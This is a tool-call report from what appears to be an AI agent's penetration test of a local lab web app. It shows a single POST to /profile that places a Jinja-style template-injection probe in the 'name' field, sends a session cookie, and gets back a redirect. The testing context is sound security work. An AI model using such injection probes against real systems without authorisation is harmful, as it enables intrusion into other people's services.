# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Call ID**: 3ELDwE2u59cevByk9qfQqq8xCuV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={% if 1==1 %}{{7*7}}{% endif %}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (486 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 167

name=%7B%25+if+1%3D%3D1+%25%7D%7B%7B7%2A7%7D%7D%7B%25+endif+%25%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 136ns, connect: 149.364µs, server: 16.814599ms, total: 27.618154ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:486] saved to /home/djx/yakit-projects/temp/http-request-3126381869.txt
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-1776035290.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:19:52 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
